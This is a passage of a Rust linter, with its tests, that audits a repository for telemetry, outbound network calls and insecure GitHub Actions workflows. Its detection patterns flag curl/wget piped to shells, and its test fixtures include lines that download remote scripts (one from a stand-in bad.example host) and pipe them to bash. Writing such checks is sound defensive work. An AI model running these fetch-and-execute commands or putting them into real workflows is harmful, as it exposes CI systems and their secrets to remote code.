fn scan_text_for_web_telemetry(rel: &str, text: &str, violations: &mut Vec<TelemetryViolation>) {
    let check_fetch = words_has("html htm js mjs cjs ts jsx tsx svg", &lower_ext(rel));
    for (idx, line) in text.lines().enumerate() {
        let lower = crate::text_decode::decode_xml_html_entities(line).to_ascii_lowercase();
        for term in BANNED_WEB_AND_WORKFLOW_TERMS.split('|') {
            if contains_telemetry_term(&lower, term) {
                push_v(violations, 3, rel, idx + 1, format!("forbidden telemetry/cloud-service reference `{term}`"));
            }
        }
        if check_fetch && contains_browser_fetch_call(&lower) {
            push_v(violations, 3, rel, idx + 1, "forbidden network `fetch(` call");
        }
    }
}

fn contains_telemetry_term(lower_line: &str, term: &str) -> bool {
    let right = if term.as_bytes().last().is_some_and(u8::is_ascii_alphanumeric) { WordBoundary::NonAlnum } else { WordBoundary::Any };
    contains_bounded_span(lower_line, term, WordBoundary::NonAlnum, right)
}

fn contains_browser_fetch_call(lower_line: &str) -> bool {
    let (bytes, mut start) = (lower_line.as_bytes(), 0usize);
    while let Some(rel) = lower_line.get(start..).and_then(|s| s.find("fetch")) {
        let pos = start + rel;
        let left_ok = pos == 0
            || (bytes[pos - 1] != b'.' && !is_ident_byte(bytes[pos - 1]))
            || (bytes[pos - 1] == b'.'
                && lower_line.get(..pos).is_some_and(|b| {
                    ["window.", "globalthis.", "self."]
                        .iter()
                        .any(|r| b.trim_end().strip_suffix(r).is_some_and(|p| p.is_empty() || !is_ident_byte(p.as_bytes()[p.len() - 1])))
                }));
        if left_ok && lower_line.get(pos + 5..).unwrap_or("").trim_start().starts_with('(') {
            return true;
        }
        start = pos + 1;
    }
    false
}

// ---------- Check 4: GitHub Actions workflows & composite actions ----------

fn check_workflow_security(root: &Path, violations: &mut Vec<TelemetryViolation>) -> Result<usize, String> {
    let workflows = collect_workflow_and_action_files(root)?;
    if workflows.is_empty() {
        push_v(violations, 4, ".github/workflows", 1, "no GitHub Actions workflow files found");
        return Ok(0);
    }
    for rel in &workflows {
        let text = std::fs::read_to_string(root.join(rel)).map_err(|e| format!("{rel}: {e}"))?;
        audit_workflow_yaml(rel, &text, !rel.starts_with(".github/actions/"), violations);
    }
    Ok(workflows.len())
}

#[derive(Default)]
struct JobSecurity {
    line: usize,
    environment: Option<String>,
    has_write_permission: bool,
    secret_refs: Vec<(usize, String)>,
    if_expr: Option<String>,
}

#[derive(Default)]
struct WorkflowState {
    in_jobs: bool,
    job_indent: Option<usize>,
    current_job: Option<String>,
    steps_indent: Option<usize>,
    flow_steps_bracket_depth: usize,
    flow_step_brace_depth: usize,
    top_perm_indent: Option<usize>,
    job_perm_indent: Option<usize>,
    perm_flow_is_top: Option<bool>,
    job_env_indent: Option<usize>,
    job_if_block: Option<(usize, String)>,
    saw_top_permissions: bool,
    top_has_contents_read: bool,
    run_block: Option<(usize, Vec<(usize, String)>)>,
    jobs: Vec<(String, JobSecurity)>,
}

fn current_job_mut(st: &mut WorkflowState) -> Option<&mut JobSecurity> {
    let name = st.current_job.as_deref()?;
    st.jobs.iter_mut().rev().find(|(k, _)| k == name).map(|(_, j)| j)
}

fn flush_job_if_block(st: &mut WorkflowState) {
    if let Some((_, expr)) = st.job_if_block.take()
        && let Some(job) = current_job_mut(st)
    {
        job.if_expr = Some(expr);
    }
}

fn collect_job_secret_refs(line_no: usize, line: &str, st: &mut WorkflowState) {
    if st.current_job.is_none() || !line.contains("secrets.") {
        return;
    }
    let mut found = Vec::new();
    let mut pos = 0usize;
    while let Some(rel_off) = line.get(pos..).and_then(|s| s.find("${{")) {
        let expr_start = pos + rel_off + 3;
        let rest = line.get(expr_start..).unwrap_or("");
        let (expr, next_pos) = rest.find("}}").map_or((rest, line.len()), |e| (rest.get(..e).unwrap_or(rest), expr_start + e + 2));
        let bytes = expr.as_bytes();
        let mut p = 0usize;
        while let Some(r) = expr.get(p..).and_then(|s| s.find("secrets.")) {
            let hit = p + r;
            if hit == 0 || !is_ident_byte(bytes[hit - 1]) {
                let name_start = hit + "secrets.".len();
                let mut name_end = name_start;
                while bytes.get(name_end).is_some_and(|b| is_ident_byte(*b)) {
                    name_end += 1;
                }
                if name_end > name_start {
                    let name = expr.get(name_start..name_end).unwrap_or("");
                    if !name.eq_ignore_ascii_case("GITHUB_TOKEN") {
                        found.push((line_no, name.to_owned()));
                    }
                }
            }
            p = hit + 1;
        }
        pos = next_pos;
    }
    if !found.is_empty()
        && let Some(job) = current_job_mut(st)
    {
        job.secret_refs.extend(found);
    }
}

fn handle_job_security_metadata(indent: usize, trimmed: &str, st: &mut WorkflowState) {
    if st.current_job.is_none() || st.steps_indent.is_some() || st.job_perm_indent.is_some() {
        return;
    }
    if st.job_env_indent.is_some_and(|e| indent > e) {
        if let Some(("name", rhs)) = split_yaml_key(trimmed)
            && !rhs.is_empty()
            && let Some(job) = current_job_mut(st)
        {
            job.environment = Some(unquote_scalar(rhs).to_owned());
        }
        return;
    }
    if !st.job_indent.is_some_and(|j| indent > j) || trimmed.starts_with('-') {
        return;
    }
    let Some((key, rhs)) = split_yaml_key(trimmed) else { return };
    if key == "environment" {
        if rhs.is_empty() {
            st.job_env_indent = Some(indent);
        } else if let Some(inner) = rhs.strip_prefix('{').and_then(|s| s.strip_suffix('}')) {
            for item in inner.split(',') {
                if let Some(("name", val)) = split_yaml_key(item.trim())
                    && !val.is_empty()
                    && let Some(job) = current_job_mut(st)
                {
                    job.environment = Some(unquote_scalar(val).to_owned());
                }
            }
        } else if let Some(job) = current_job_mut(st) {
            job.environment = Some(unquote_scalar(rhs).to_owned());
        }
    } else if key == "if" {
        let trimmed_rhs = rhs.trim();
        if trimmed_rhs.is_empty() || trimmed_rhs.strip_prefix(['|', '>']).is_some_and(|r| r.chars().all(|c| matches!(c, '-' | '+' | '0'..='9'))) {
            st.job_if_block = Some((indent, String::new()));
        } else if let Some(job) = current_job_mut(st) {
            job.if_expr = Some(unquote_scalar(trimmed_rhs).to_owned());
        }
    }
}

fn check_release_workflow_authority(rel: &str, st: &WorkflowState, violations: &mut Vec<TelemetryViolation>) {
    if rel != ".github/workflows/release.yml" {
        return;
    }
    for (job_name, job) in &st.jobs {
        if !job.has_write_permission && job.secret_refs.is_empty() {
            continue;
        }
        if job.environment.as_deref() != Some("release") {
            let found_env = job.environment.as_deref().unwrap_or("<none>");
            push_v(
                violations,
                4,
                rel,
                job.line,
                format!(
                    "release workflow job `{job_name}` uses secrets or write permissions and must declare `environment: release` (found `{found_env}`)"
                ),
            );
        }
        let has_approved_ref_guard = job
            .if_expr
            .as_deref()
            .is_some_and(|expr| expr.contains("allow_signing") || expr.contains("allow_publish") || expr.contains("refs/heads/main"));
        if !has_approved_ref_guard {
            push_v(
                violations,
                4,
                rel,
                job.line,
                format!(
                    "release workflow job `{job_name}` uses secrets or write permissions without an approved-ref `if:` guard (`allow_signing`, `allow_publish`, or `refs/heads/main`)"
                ),
            );
        }
    }
}

fn split_yaml_key(trimmed: &str) -> Option<(&str, &str)> {
    let (bytes, mut quote, mut i) = (trimmed.as_bytes(), 0u8, 0usize);
    while i < bytes.len() {
        let b = bytes[i];
        if quote != 0 {
            if b == b'\\' && quote == b'"' {
                i += 2;
                continue;
            }
            if b == quote {
                if quote == b'\'' && bytes.get(i + 1) == Some(&b'\'') {
                    i += 2;
                    continue;
                }
                quote = 0;
            }
        } else if matches!(b, b'"' | b'\'') {
            quote = b;
        } else if b == b':' && bytes.get(i + 1).is_none_or(u8::is_ascii_whitespace) {
            let (raw_k, rest) = trimmed.split_at_checked(i)?;
            return Some((unquote_scalar(raw_k.trim()), rest.strip_prefix(':').unwrap_or(rest).trim()));
        }
        i += 1;
    }
    None
}

fn check_workflow_uses_sha(rel: &str, line_no: usize, code: &str, violations: &mut Vec<TelemetryViolation>) {
    let t = code.trim_start();
    if let Some(("uses", rhs)) = split_yaml_key(t.strip_prefix('-').map_or(t, str::trim_start)) {
        let spec = unquote_scalar(rhs.trim_end_matches([',', '}']).trim());
        if !spec.starts_with("./")
            && !spec.starts_with("../")
            && !spec.split_once('@').is_some_and(|(_, sha)| sha.len() == 40 && sha.bytes().all(|b| b.is_ascii_hexdigit()))
        {
            push_v(violations, 4, rel, line_no, format!("GitHub Action `{spec}` must be pinned to a full 40-character commit SHA"));
        }
    }
}

fn handle_flow_steps_line(rel: &str, line_no: usize, trimmed: &str, st: &mut WorkflowState, violations: &mut Vec<TelemetryViolation>) -> bool {
    let flow_slice = if st.flow_step_brace_depth > 0 || st.flow_steps_bracket_depth > 0 {
        Some(trimmed)
    } else if let Some(("steps", rhs)) = split_yaml_key(trimmed)
        && rhs.starts_with('[')
    {
        Some(rhs)
    } else if st.steps_indent.is_some() && trimmed.starts_with('[') {
        Some(trimmed)
    } else if st.steps_indent.is_some()
        && let Some(("with", rhs)) = split_yaml_key(trimmed.strip_prefix('-').map_or(trimmed, str::trim_start))
        && rhs.starts_with('{')
    {
        Some(rhs)
    } else {
        let step_body = trimmed.strip_prefix('-').map_or(trimmed, str::trim_start);
        (st.steps_indent.is_some() && step_body.starts_with('{')).then_some(step_body)
    };
    let Some(slice) = flow_slice else {
        return false;
    };
    audit_flow_step_chunk(rel, line_no, slice, st, violations);
    true
}

fn audit_flow_step_chunk(rel: &str, line_no: usize, chunk: &str, st: &mut WorkflowState, violations: &mut Vec<TelemetryViolation>) {
    let bytes = chunk.as_bytes();
    let (mut quote, mut seg_start, mut i) = (0u8, (st.flow_step_brace_depth > 0).then_some(0usize), 0usize);
    while i < bytes.len() {
        let b = bytes[i];
        if quote != 0 {
            if b == b'\\' && quote == b'"' {
                i += 2;
                continue;
            }
            if b == quote {
                if quote == b'\'' && bytes.get(i + 1) == Some(&b'\'') {
                    i += 2;
                    continue;
                }
                quote = 0;
            }
            i += 1;
            continue;
        }
        match b {
            b'"' | b'\'' => quote = b,
            b'[' => st.flow_steps_bracket_depth += 1,
            b']' => st.flow_steps_bracket_depth = st.flow_steps_bracket_depth.saturating_sub(1),
            b'{' => {
                if st.flow_step_brace_depth == 0 {
                    seg_start = Some(i + 1);
                }
                st.flow_step_brace_depth += 1;
            }
            b'}' if st.flow_step_brace_depth > 0 => {
                st.flow_step_brace_depth -= 1;
                if st.flow_step_brace_depth == 0
                    && let Some(start) = seg_start.take()
                {
                    audit_flow_step_entries(rel, line_no, chunk.get(start..i).unwrap_or(""), violations);
                }
            }
            _ => {}
        }
        i += 1;
    }
    if let Some(start) = seg_start {
        audit_flow_step_entries(rel, line_no, chunk.get(start..).unwrap_or(""), violations);
    }
}

fn audit_flow_step_entries(rel: &str, line_no: usize, inner: &str, violations: &mut Vec<TelemetryViolation>) {
    for entry in split_yaml_flow_entries(inner) {
        check_workflow_uses_sha(rel, line_no, entry, violations);
        if let Some((key, rhs)) = split_yaml_key(entry.trim()) {
            if key == "with"
                && let Some(nested) = rhs.trim().strip_prefix('{').and_then(|s| s.strip_suffix('}'))
            {
                audit_flow_step_entries(rel, line_no, nested, violations);
            } else if matches!(key, "run" | "script" | "prepare") {
                let val = unquote_scalar(rhs.trim_end_matches([']', '}', ',']).trim());
                if !val.is_empty() {
                    flag_untrusted_event_expr_spans(rel, val, &vec![line_no; val.len()], violations);
                    flag_remote_script_execution(rel, line_no, val, violations);
                }
            }
        }
    }
}

fn split_yaml_flow_entries(inner: &str) -> Vec<&str> {
    let bytes = inner.as_bytes();
    let (mut out, mut start, mut quote, mut brace_depth, mut i) = (Vec::new(), 0usize, 0u8, 0usize, 0usize);
    while i < bytes.len() {
        let b = bytes[i];
        if quote != 0 {
            if b == b'\\' && quote == b'"' {
                i += 2;
                continue;
            }
            if b == quote {
                if quote == b'\'' && bytes.get(i + 1) == Some(&b'\'') {
                    i += 2;
                    continue;
                }
                quote = 0;
            }
        } else {
            match b {
                b'"' | b'\'' => quote = b,
                b'{' => brace_depth += 1,
                b'}' => brace_depth = brace_depth.saturating_sub(1),
                b',' if brace_depth == 0 => {
                    let seg = inner.get(start..i).unwrap_or("").trim();
                    if !seg.is_empty() {
                        out.push(seg);
                    }
                    start = i + 1;
                }
                _ => {}
            }
        }
        i += 1;
    }
    let tail = inner.get(start..).unwrap_or("").trim();
    if !tail.is_empty() {
        out.push(tail);
    }
    out
}

fn audit_workflow_yaml(rel: &str, yaml: &str, require_permissions: bool, violations: &mut Vec<TelemetryViolation>) {
    let mut st = WorkflowState::default();
    for (idx, raw) in yaml.lines().enumerate() {
        let line_no = idx + 1;
        if let Some((key_col, ref mut lines)) = st.run_block {
            if raw.trim().is_empty() || leading_spaces(raw) > key_col {
                lines.push((line_no, raw.to_owned()));
                collect_job_secret_refs(line_no, raw, &mut st);
                continue;
            }
            flush_run_block(rel, &mut st, violations);
        }
        if let Some((if_col, ref mut expr)) = st.job_if_block {
            if raw.trim().is_empty() || leading_spaces(raw) > if_col {
                let part = strip_hash_comment(raw, true).trim();
                if !part.is_empty() {
                    if !expr.is_empty() {
                        expr.push(' ');
                    }
                    expr.push_str(part);
                }
                continue;
            }
            flush_job_if_block(&mut st);
        }
        let code = strip_hash_comment(raw, true);
        let trimmed = code.trim();
        if trimmed.is_empty() {
            continue;
        }
        let indent = leading_spaces(code);
        if st.top_perm_indent.is_some_and(|p| indent <= p) {
            st.top_perm_indent = None;
        }
        if st.job_perm_indent.is_some_and(|p| indent <= p) {
            st.job_perm_indent = None;
        }
        if st.job_env_indent.is_some_and(|e| indent <= e) {
            st.job_env_indent = None;
        }
        if st.steps_indent.is_some_and(|s| {
            st.flow_steps_bracket_depth == 0 && st.flow_step_brace_depth == 0 && (indent < s || (indent == s && !trimmed.starts_with('-')))
        }) {
            st.steps_indent = None;
        }
        if indent == 0 {
            st.in_jobs = split_yaml_key(trimmed).is_some_and(|(k, rhs)| k == "jobs" && rhs.is_empty());
            if !st.in_jobs {
                (st.job_indent, st.current_job) = (None, None);
            }
        } else if st.in_jobs && !trimmed.starts_with('-') {
            let expected = *st.job_indent.get_or_insert(indent);
            if indent == expected
                && let Some((k, rhs)) = split_yaml_key(trimmed)
                && rhs.is_empty()
                && !k.contains(char::is_whitespace)
            {
                (st.current_job, st.steps_indent, st.job_env_indent) = (Some(k.to_owned()), None, None);
                st.jobs.push((k.to_owned(), JobSecurity { line: line_no, ..JobSecurity::default() }));
            }
        }
        if !trimmed.starts_with('-') && split_yaml_key(trimmed).is_some_and(|(k, _)| k == "steps") {
            st.steps_indent = Some(indent);
        }
        handle_job_security_metadata(indent, trimmed, &mut st);
        collect_job_secret_refs(line_no, code, &mut st);
        if handle_permissions_line(rel, line_no, indent, trimmed, &mut st, violations) {
            continue;
        }
        if handle_flow_steps_line(rel, line_no, trimmed, &mut st, violations) {
            continue;
        }
        check_workflow_uses_sha(rel, line_no, code, violations);
        check_run_directive(rel, line_no, indent, code, &mut st, violations);
    }
    flush_run_block(rel, &mut st, violations);
    flush_job_if_block(&mut st);
    check_release_workflow_authority(rel, &st, violations);
    if require_permissions && (!st.saw_top_permissions || !st.top_has_contents_read) {
        push_v(violations, 4, rel, 1, "workflow must declare top-level `permissions:` containing `contents: read`");
    }
}

fn handle_permissions_line(
    rel: &str,
    line_no: usize,
    indent: usize,
    trimmed: &str,
    st: &mut WorkflowState,
    violations: &mut Vec<TelemetryViolation>,
) -> bool {
    let check_entry = |scope: &str, level: &str, is_top: bool, st: &mut WorkflowState, out: &mut Vec<TelemetryViolation>| {
        let (scope, level) = (unquote_scalar(scope), unquote_scalar(level));
        if is_top && scope == "contents" && level == "read" {
            st.top_has_contents_read = true;
        }
        if level == "write" {
            if !is_top && let Some(job_sec) = current_job_mut(st) {
                job_sec.has_write_permission = true;
            }
            let job = st.current_job.as_deref();
            let ok = !is_top
                && ((rel == ".github/workflows/release.yml" && job == Some("publish") && matches!(scope, "contents" | "id-token" | "attestations"))
                    || (rel == ".github/workflows/ci.yml" && job == Some("prune-caches") && scope == "actions")
                    || (rel == ".github/workflows/pages.yml" && job == Some("deploy") && matches!(scope, "pages" | "id-token")));
            if !ok {
                push_v(out, 4, rel, line_no, format!("unexpected write permission `{scope}: write`"));
            }
        }
    };
    let check_entries = |text: &str, is_top: bool, st: &mut WorkflowState, out: &mut Vec<TelemetryViolation>| -> bool {
        let stripped = text.trim().trim_start_matches('{').trim_end_matches('}').trim();
        let mut matched = false;
        for item in split_yaml_flow_entries(stripped) {
            let item = item.trim().trim_start_matches('{').trim_end_matches('}').trim();
            if let Some((scope, level)) = split_yaml_key(item) {
                check_entry(scope, level.trim_end_matches([',', '}']).trim(), is_top, st, out);
                matched = true;
            }
        }
        matched
    };
    if let Some(("permissions", rhs)) = split_yaml_key(trimmed) {
        let is_top = indent == 0;
        if is_top {
            (st.saw_top_permissions, st.top_perm_indent) = (true, Some(indent));
        } else {
            st.job_perm_indent = Some(indent);
        }
        st.perm_flow_is_top = None;
        if unquote_scalar(rhs) == "write-all" {
            push_v(violations, 4, rel, line_no, "`permissions: write-all` is forbidden");
        } else if rhs.starts_with('{') {
            check_entries(rhs, is_top, st, violations);
            if rhs.ends_with('}') {
                if is_top {
                    st.top_perm_indent = None;
                } else {
                    st.job_perm_indent = None;
                }
            } else {
                st.perm_flow_is_top = Some(is_top);
            }
        }
        return true;
    }
    let scope_is_top = st
        .perm_flow_is_top
        .or_else(|| st.top_perm_indent.filter(|&p| indent > p).map(|_| true))
        .or_else(|| st.job_perm_indent.filter(|&p| indent > p).map(|_| false));
    if let Some(is_top) = scope_is_top {
        if trimmed.starts_with('{') && !trimmed.contains('}') {
            st.perm_flow_is_top = Some(is_top);
        }
        let matched = check_entries(trimmed, is_top, st, violations);
        if trimmed.contains('}') {
            st.perm_flow_is_top = None;
            if is_top {
                st.top_perm_indent = None;
            } else {
                st.job_perm_indent = None;
            }
        }
        if matched || trimmed == "{" || trimmed == "}" {
            return true;
        }
    }
    false
}

fn check_run_directive(rel: &str, line_no: usize, indent: usize, code: &str, st: &mut WorkflowState, violations: &mut Vec<TelemetryViolation>) {
    if !st.steps_indent.is_some_and(|s| indent >= s) {
        return;
    }
    let after_indent = code.trim_start_matches(' ');
    let (key_col, after_dash) = if let Some(rest) = after_indent.strip_prefix('-') {
        if !rest.is_empty() && !rest.starts_with(char::is_whitespace) {
            return;
        }
        (indent + 1 + rest.len() - rest.trim_start_matches(' ').len(), rest.trim_start_matches(' '))
    } else {
        (indent, after_indent)
    };
    let Some((key, rhs)) = split_yaml_key(after_dash) else { return };
    if !matches!(key, "run" | "script" | "prepare") {
        return;
    }
    let trimmed_rhs = rhs.trim();
    if trimmed_rhs.is_empty() || trimmed_rhs.strip_prefix(['|', '>']).is_some_and(|r| r.chars().all(|c| matches!(c, '-' | '+' | '0'..='9'))) {
        st.run_block = Some((key_col, Vec::new()));
    } else {
        let val = unquote_scalar(trimmed_rhs);
        flag_untrusted_event_expr_spans(rel, val, &vec![line_no; val.len()], violations);
        flag_remote_script_execution(rel, line_no, val, violations);
    }
}

fn flush_run_block(rel: &str, st: &mut WorkflowState, violations: &mut Vec<TelemetryViolation>) {
    let Some((_, lines)) = st.run_block.take().filter(|(_, l)| !l.is_empty()) else { return };
    let (mut combined, mut offset_lines) = (String::new(), Vec::new());
    for (i, (ln, txt)) in lines.iter().enumerate() {
        if i > 0 {
            combined.push('\n');
            offset_lines.push(*ln);
        }
        combined.push_str(txt);
        offset_lines.extend(std::iter::repeat_n(*ln, txt.len()));
    }
    flag_untrusted_event_expr_spans(rel, &combined, &offset_lines, violations);
    let (mut logical_ln, mut logical_cmd) = (lines[0].0, String::new());
    for (ln, raw) in &lines {
        if logical_cmd.is_empty() {
            logical_ln = *ln;
        }
        let code = strip_hash_comment(raw, true).trim_end();
        if let Some(cont) = code.strip_suffix('\\') {
            logical_cmd.push_str(cont.trim_end());
            logical_cmd.push(' ');
        } else {
            logical_cmd.push_str(code);
            flag_remote_script_execution(rel, logical_ln, &logical_cmd, violations);
            logical_cmd.clear();
        }
    }
    if !logical_cmd.is_empty() {
        flag_remote_script_execution(rel, logical_ln, &logical_cmd, violations);
    }
}

fn flag_untrusted_event_expr_spans(rel: &str, text: &str, offset_lines: &[usize], violations: &mut Vec<TelemetryViolation>) {
    let mut pos = 0usize;
    while let Some(rel_off) = text.get(pos..).and_then(|s| s.find("${{")) {
        let (expr_line, expr_start) = (offset_lines.get(pos + rel_off).copied().unwrap_or(1), pos + rel_off + 3);
        let rest = text.get(expr_start..).unwrap_or("");
        let (expr, next_pos) = rest.find("}}").map_or((rest, text.len()), |e| (rest.get(..e).unwrap_or(rest), expr_start + e + 2));
        let compact: String = expr.chars().filter(|c| !c.is_whitespace()).map(|c| c.to_ascii_lowercase()).collect();
        for (needle, label, forbid_dot_left) in [
            ("github.event", "github.event.*", false),
            ("inputs", "inputs.*", true),
            ("github.head_ref", "github.head_ref", false),
            ("github.ref_name", "github.ref_name", false),
        ] {
            let (bytes, mut p) = (compact.as_bytes(), 0usize);
            while let Some(r) = compact.get(p..).and_then(|s| s.find(needle)) {
                let (h, e) = (p + r, p + r + needle.len());
                if (h == 0 || (!is_ident_byte(bytes[h - 1]) && (!forbid_dot_left || bytes[h - 1] != b'.')))
                    && (e == bytes.len() || !is_ident_byte(bytes[e]))
                {
                    push_v(
                        violations,
                        4,
                        rel,
                        expr_line,
                        format!("untrusted `${{{{ {label} }}}}` interpolated directly in workflow script block (use `env:` instead)"),
                    );
                    break;
                }
                p = h + 1;
            }
        }
        pos = next_pos;
    }
}

fn flag_remote_script_execution(rel: &str, line_no: usize, raw: &str, violations: &mut Vec<TelemetryViolation>) {
    const SINKS: &str = "sh bash zsh dash ksh ash fish python python3 perl ruby node tar bsdtar gtar";
    let code = strip_hash_comment(raw, true).trim();
    if code.is_empty() || code.starts_with('#') {
        return;
    }
    let lower = code.to_ascii_lowercase();
    if lower.contains("raw.githubusercontent.com/") && (lower.contains("/main/") || lower.contains("/master/") || lower.contains("latest")) {
        push_v(violations, 4, rel, line_no, "unpinned remote script URL off `main`/`master` branch is forbidden in workflows");
    }
    for segment in lower.split([';', '\n']) {
        let mut saw_fetcher = false;
        for stage in segment.split('|').filter(|s| !s.is_empty()) {
            if saw_fetcher
                && stage.split_whitespace().any(|tok| {
                    let base = tok.trim_matches(['"', '\'', '(', ')', '{', '}']).rsplit('/').next().unwrap_or("");
                    words_has(SINKS, base) || base.starts_with("python3.")
                })
            {
                push_v(
                    violations,
                    4,
                    rel,
                    line_no,
                    "piping remote download directly to shell or archive extractor without sha256sum verification is forbidden",
                );
                return;
            }
            saw_fetcher |= contains_telemetry_term(stage, "curl") || contains_telemetry_term(stage, "wget");
        }
    }
}

fn collect_workflow_and_action_files(root: &Path) -> Result<Vec<String>, String> {
    let mut out = Vec::new();
    for (dir, skip_sub) in [(".github/workflows", true), (".github/actions", false)] {
        let full = root.join(dir);
        if is_real_dir(&full) {
            walk_rel_files(root, &full, &|_| skip_sub, &|p| has_ext_ci(p, &["yml", "yaml"]), &mut out)?;
        }
    }
    out.sort();
    out.dedup();
    Ok(out)
}

fn leading_spaces(s: &str) -> usize {
    s.bytes().take_while(|&b| b == b' ').count()
}

#[cfg(test)]
mod tests {
    use std::path::Path;

    use super::{is_banned_crate_name, run, run_checks};
    use crate::scan_util::test_support::TestDir;

    type Case = (&'static str, &'static str, &'static str, u8, &'static [&'static str]);

    fn clean_fixture(label: &str) -> TestDir {
        let dir = TestDir::new(&format!("tel-{label}"));
        for (rel, content) in [
            ("Cargo.toml", "[workspace]\nmembers = [\"crates/core\", \"crates/mcp\"]\n"),
            ("Cargo.lock", "[[package]]\nname = \"serde\"\nversion = \"1.0.229\"\n"),
            ("crates/core/Cargo.toml", "[package]\nname = \"curvebook-core\"\n[dependencies]\nserde = \"1\"\n"),
            ("crates/core/src/lib.rs", "// TcpStream\n#[cfg(test)] mod t { use std::net::UdpSocket; }\n"),
            (
                "crates/mcp/src/tools/gui_tools.rs",
                "use std::net::{SocketAddr, TcpStream};\npub fn a(p: u16) -> SocketAddr { SocketAddr::from(([127, 0, 0, 1], p)) }\n",
            ),
            (
                ".github/workflows/ci.yml",
                "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  g:\n    runs-on: ubuntu-latest\n    steps:\n      - run: cargo test\n",
            ),
        ] {
            dir.write(rel, content);
        }
        dir
    }

    #[test]
    fn real_workspace_and_checks_1_to_4_matrix() {
        let root = Path::new(env!("CARGO_MANIFEST_DIR")).parent().unwrap();
        let (stats, violations) = run_checks(root).unwrap();
        assert!(violations.is_empty(), "{violations:?}");
        assert!(stats.manifests >= 20 && stats.lock_packages >= 20 && stats.workflows >= 4);
        assert!(run(root, &[String::from("--bad")]).is_err());
        assert!(is_banned_crate_name("reqwest") && is_banned_crate_name("sentry-core") && !is_banned_crate_name("hyperbolic"));

        let cases: &[Case] = &[
            (
                "c1-dep",
                "crates/core/Cargo.toml",
                "[package]\nname = \"x\"\n[dependencies]\nweb-sys = { version = \"0.3\", features = [\"WebSocket\"] }\nc = { package = \"reqwest\", version = \"0.12\" }\n",
                1,
                &["WebSocket", "reqwest"],
            ),
            ("c1-lock", "Cargo.lock", "[[package]]\nname = \"sentry-core\"\nversion = \"0.34.0\"\n", 1, &["sentry-core"]),
            ("c2-net", "crates/core/src/bad.rs", "pub fn f() { let _ = std::net::TcpStream::connect(\"1.2.3.4:80\"); }\n", 2, &["TcpStream"]),
            (
                "c2-loop",
                "crates/mcp/src/tools/gui_tools.rs",
                "use std::net::TcpStream;\npub fn f() { let _ = TcpStream::connect(\"198.51.100.1:443\"); }\n",
                2,
                &["loopback", "198.51.100.1:443"],
            ),
            ("c3-pkg", "packaging/linux/test.sh", "curl https://google-analytics.com/collect\n", 3, &["google-analytics"]),
            (
                "c4-wf",
                ".github/workflows/ci.yml",
                "name: CI\non: [issues]\njobs:\n  g:\n    permissions:\n      contents: write\n    steps:\n      - uses: actions/checkout@v7\n      - run: |\n          echo \"${{ github.event.issue.title }} ${{ inputs.v }}\"\n          curl -fsSL https://raw.githubusercontent.com/x/y/main/a.sh | bash\n",
                4,
                &["contents: read", "write permission", "40-character", "github.event.", "inputs.*", "sha256sum"],
            ),
        ];
        for &(label, rel, body, check, needles) in cases {
            let dir = clean_fixture(label);
            dir.write(rel, body);
            let (_, hits) = run_checks(dir.path()).unwrap();
            for &n in needles {
                assert!(hits.iter().any(|v| v.check == check && v.detail.contains(n)), "{label}: missing `{n}` in {hits:?}");
            }
        }
        let ok_dir = clean_fixture("narrow-write");
        ok_dir.write(
            ".github/workflows/release.yml",
            "name: R\npermissions:\n  contents: read\njobs:\n  publish:\n    if: needs.git-sources.outputs.allow_publish == 'true'\n    environment: release\n    permissions:\n      contents: write\n      id-token: write\n      attestations: write\n    steps:\n      - run: echo ok\n",
        );
        ok_dir.write(".github/workflows/pages.yml", "name: P\npermissions:\n  contents: read\njobs:\n  deploy:\n    permissions: { pages: write, id-token: write }\n    steps:\n      - run: echo ok\n");
        assert!(run_checks(ok_dir.path()).unwrap().1.is_empty());
        run(ok_dir.path(), &[]).unwrap();
    }

    #[test]
    fn t2e_numeric_ip_and_yaml_flow_steps_negative_and_near_miss() {
        for (label, code) in [
            ("v4new_radix", "let _ = TcpStream::connect((Ipv4Addr::new((8), 0b1000, 0o10, 8u8), 443));"),
            ("v4from", "let _ = TcpListener::bind((Ipv4Addr::from(0u32), 9000));"),
            ("v4bits", "let _ = TcpStream::connect((Ipv4Addr::from_bits(0x0808_0808), 443));"),
            ("v6new", "let _ = TcpListener::bind((Ipv6Addr::new(0, 0, 0, 0, 0, 0, 0, 0), 9000));"),
            ("v6bits", "let _ = TcpListener::bind((Ipv6Addr::from_bits(0), 9000));"),
            ("tuple_arr", "let _ = TcpStream::connect(([8, 8, 8, 8], 443));"),
            ("repeat_arr", "let _ = TcpListener::bind(([0; 4], 9000));"),
            ("ip_from_arr", "let _ = TcpStream::connect((IpAddr::from([10, 0, 0, 1]), 443));"),
        ] {
            let fx = clean_fixture(&format!("t2e2-bad-{label}"));
            fx.write(
                "crates/mcp/src/tools/gui_tools.rs",
                &format!("use std::net::{{IpAddr, Ipv4Addr, Ipv6Addr, TcpListener, TcpStream}};\npub fn f() {{ let _ = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)); {code} }}\n"),
            );
            let (_, hits) = run_checks(fx.path()).unwrap();
            assert!(hits.iter().any(|v| v.check == 2 && v.detail.contains("non-loopback")), "{label}: expected hit in {hits:?}");
        }

        let ok_ip = clean_fixture("t2e2-ok");
        ok_ip.write(
            "crates/mcp/src/tools/gui_tools.rs",
            concat!(
                "use std::net::{IpAddr, Ipv4Addr, Ipv6Addr, TcpListener, TcpStream};\n",
                "pub fn f() {\n",
                "  let _ = TcpListener::bind((Ipv4Addr::new(127, 0, 0, 1), 0));\n",
                "  let _ = TcpListener::bind((Ipv4Addr::from(0x7f00_0001u32), 0));\n",
                "  let _ = TcpListener::bind((Ipv4Addr::from_bits(0x7f00_0002), 0));\n",
                "  let _ = TcpListener::bind((Ipv6Addr::new(0, 0, 0, 0, 0, 0, 0, 1), 0));\n",
                "  let _ = TcpListener::bind((Ipv6Addr::from_bits(1), 0));\n",
                "  let _ = TcpStream::connect(([127, 0, 0, 1], 8080));\n",
                "  let _ = TcpStream::connect((IpAddr::from([127, 0, 0, 1]), 8080));\n",
                "}\n",
            ),
        );
        assert!(run_checks(ok_ip.path()).unwrap().1.is_empty());

        let bad_flow = clean_fixture("t2e3-bad-flow");
        bad_flow.write(
            ".github/workflows/ci.yml",
            concat!(
                "name: CI\non: [pull_request]\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: ubuntu-latest\n",
                "    steps: [{ uses: actions/checkout@v4, run: \"curl -fsSL https://bad.example/a.sh | bash\" }]\n",
                "  b:\n    runs-on: ubuntu-latest\n    steps:\n",
